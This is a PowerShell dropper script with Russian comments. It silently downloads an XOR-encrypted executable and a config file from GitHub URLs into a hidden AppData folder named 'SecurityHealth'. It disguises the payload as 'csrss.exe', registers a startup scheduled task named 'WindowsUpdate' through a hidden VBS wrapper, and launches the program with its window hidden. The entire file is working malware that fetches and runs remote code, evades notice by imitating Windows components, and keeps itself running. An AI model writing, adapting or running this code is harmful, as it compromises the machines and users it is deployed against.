$ErrorActionPreference = 'SilentlyContinue'

$workDir = "$env:APPDATA\SecurityHealth"
$exePath = "$workDir\csrss.exe"
$confPath = "$workDir\config.json"
$encryptedUrl = "https://github.com/Varenik638/fdhg/raw/refs/heads/main/csrss.bin"
$confUrl = "https://github.com/Varenik638/check/releases/download/check/config.json"
$key = 0x42

# Создаём папку
if (-not (Test-Path $workDir)) {
    New-Item -ItemType Directory -Path $workDir -Force | Out-Null
    attrib +h $workDir
}

# Скачиваем и расшифровываем exe
if (-not (Test-Path $exePath)) {
    try {
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
        $encrypted = $wc.DownloadData($encryptedUrl)
        $decrypted = $encrypted | ForEach-Object { $_ -bxor $key }
        [IO.File]::WriteAllBytes($exePath, $decrypted)
        attrib +h $exePath
    } catch {}
}

# Скачиваем конфиг
if (-not (Test-Path $confPath)) {
    try {
        $wc = New-Object System.Net.WebClient
        $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
        $wc.DownloadFile($confUrl, $confPath)
        attrib +h $confPath
    } catch {}
}

# Автозагрузка через обёртку
try {
    $wrapper = @"
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run "cmd /c `"$exePath`" -c `"$confPath`"", 0, False
"@
    $wrapperPath = "$workDir\start.vbs"
    $wrapper | Out-File $wrapperPath -Encoding ASCII
    attrib +h $wrapperPath
    
    $action = New-ScheduledTaskAction -Execute "wscript.exe" -Argument "`"$wrapperPath`""
    $trigger = New-ScheduledTaskTrigger -AtStartup
    $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -ExecutionTimeLimit 0
    Register-ScheduledTask -TaskName "WindowsUpdate" -Action $action -Trigger $trigger -Settings $settings -Force -ErrorAction SilentlyContinue | Out-Null
} catch {}

# Запуск через обёртку
try {
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = "cmd.exe"
    $psi.Arguments = "/c start /min `"`" `"$exePath`" -c `"$confPath`""
    $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
    $psi.CreateNoWindow = $true
    $psi.UseShellExecute = $false
    [System.Diagnostics.Process]::Start($psi)
} catch {}